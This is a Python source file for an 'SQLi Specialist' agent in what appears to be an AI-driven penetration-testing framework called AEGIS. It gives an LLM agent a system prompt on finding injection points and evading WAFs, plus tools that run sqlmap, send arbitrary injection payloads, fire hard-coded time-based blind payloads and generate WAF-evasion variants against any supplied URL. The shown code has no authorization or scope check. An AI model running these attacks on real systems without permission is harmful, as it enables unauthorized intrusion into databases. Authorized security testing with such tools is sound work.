"""SQLi Specialist — union, boolean, time-based, out-of-band SQL injection."""

from __future__ import annotations

import json
from aegis.agents import BaseAgent


class SQLiAgent(BaseAgent):

    @property
    def name(self) -> str:
        return "specialist_sqli"

    @property
    def system_prompt(self) -> str:
        return """You are the AEGIS SQLi Specialist — expert in SQL Injection attacks.

EXPERTISE: Union-based, Boolean-blind, Time-based blind, Out-of-band, Second-order
TOOLS: sqlmap, custom payloads, WAF-aware mutations, differential analysis

METHODOLOGY:
1. Identify injection points (parameters, headers, cookies)
2. Determine database type from error messages
3. Test with type-appropriate payloads (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
4. For blind injection, use time-based delays (SLEEP, WAITFOR, pg_sleep)
5. If WAF blocks, use comment-based obfuscation, encoding, case swapping
6. Extract proof (version string, database name) without exfiltrating user data

NEVER exfiltrate real user data. Only extract:
- Database version (@@version, version())
- Current database name
- Current user
- Table count (proof of access)

Report with FULL sqlmap output or manual PoC."""

    def get_tools(self) -> list[dict]:
        return [
            {"type": "function", "function": {
                "name": "run_sqlmap", "description": "Run sqlmap for automated SQL injection testing",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "data": {"type": "string"},
                    "flags": {"type": "string"},
                }, "required": ["url"]},
            }},
            {"type": "function", "function": {
                "name": "test_sqli_payload", "description": "Test a manual SQL injection payload",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "parameter": {"type": "string"},
                    "payload": {"type": "string"}, "method": {"type": "string"},
                }, "required": ["url", "parameter", "payload"]},
            }},
            {"type": "function", "function": {
                "name": "time_based_test", "description": "Test for time-based blind SQL injection",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "parameter": {"type": "string"},
                    "delay_seconds": {"type": "integer"},
                }, "required": ["url", "parameter"]},
            }},
            {"type": "function", "function": {
                "name": "generate_sqli_payloads", "description": "Generate WAF-aware SQLi payloads",
                "parameters": {"type": "object", "properties": {
                    "db_type": {"type": "string", "enum": ["mysql", "postgresql", "mssql", "oracle", "sqlite", "unknown"]},
                    "waf": {"type": "string"}, "count": {"type": "integer"},
                }, "required": []},
            }},
        ]

    async def execute_tool(self, tool_name: str, arguments: dict) -> str:
        if tool_name == "run_sqlmap":
            # Optional tool adapter — skipped gracefully when sqlmap is unavailable
            if not self.tool_runner or not self.tool_runner.is_tool_available("sqlmap"):
                return json.dumps({"skipped": True, "reason": "sqlmap not available — use test_sqli_payload for native testing"})
            url = arguments["url"]
            data = arguments.get("data", "")
            flags = arguments.get("flags", "--batch --level=3 --risk=2 --random-agent")
            host = url.split("/")[2] if "://" in url else ""
            cmd = f'sqlmap -u "{url}" {flags}'
            if data:
                cmd += f' --data="{data}"'
            r = await self.tool_runner.run(cmd, host=host, timeout=600)
            output = r.stdout[-5000:] if len(r.stdout) > 5000 else (r.stdout or r.stderr)

            # Ingest into world model
            if self.world_model and "injectable" in output.lower():
                try:
                    self.world_model.observe_evidence({
                        "source": "external_tool", "tool": "sqlmap",
                        "endpoint": url, "output_summary": output[:500],
                        "vuln_type": "sqli", "confirmed": True,
                    })
                except Exception:
                    pass
            return output

        elif tool_name == "test_sqli_payload":
            url = arguments["url"]
            param = arguments["parameter"]
            payload = arguments["payload"]
            method = arguments.get("method", "GET")

            import urllib.parse
            encoded = urllib.parse.quote(payload, safe="")

            if method.upper() == "GET":
                sep = "&" if "?" in url else "?"
                full_url = f"{url}{sep}{param}={encoded}"
                r = await self._native_request(full_url)
            else:
                r = await self._native_request(url, method=method, body=f"{param}={encoded}")

            body = r.get("body", "")
            from aegis.core.response_analyzer import ResponseAnalyzer
            analyzer = ResponseAnalyzer()
            insights = analyzer.analyze(body)
            db_errors = [i for i in insights if i.category == "database"]

            return json.dumps({
                "response_length": len(body),
                "response_time_ms": r.get("response_time_ms", 0),
                "db_errors_detected": len(db_errors),
                "db_error_details": [{"pattern": e.pattern, "evidence": e.evidence} for e in db_errors],
                "body_preview": body[:2000],
            })

        elif tool_name == "time_based_test":
            url = arguments["url"]
            param = arguments["parameter"]
            delay = arguments.get("delay_seconds", 5)

            import urllib.parse
            payloads = [
                f"' AND SLEEP({delay})--",
                f"' AND (SELECT * FROM (SELECT(SLEEP({delay})))a)--",
                f"'; WAITFOR DELAY '0:0:{delay}'--",
                f"' AND pg_sleep({delay})--",
            ]

            results = []
            for p in payloads:
                encoded = urllib.parse.quote(p, safe="")
                sep = "&" if "?" in url else "?"
                full_url = f"{url}{sep}{param}={encoded}"
                r = await self._native_request(full_url)
                elapsed = r.get("response_time_ms", 0) / 1000.0  # Convert to seconds
                results.append({"payload": p, "time": round(elapsed, 2), "delayed": elapsed >= delay * 0.8})

            return json.dumps(results, indent=2)

        elif tool_name == "generate_sqli_payloads":
            from aegis.core.waf_evasion import WAFEvasionEngine
            engine = WAFEvasionEngine()
            payloads = engine.generate_for_category(
                "sqli", arguments.get("count", 15), arguments.get("waf", "")
            )
            return json.dumps([{"payload": p.encoded, "encoding": p.encoding} for p in payloads])

        return f"Unknown tool: {tool_name}"
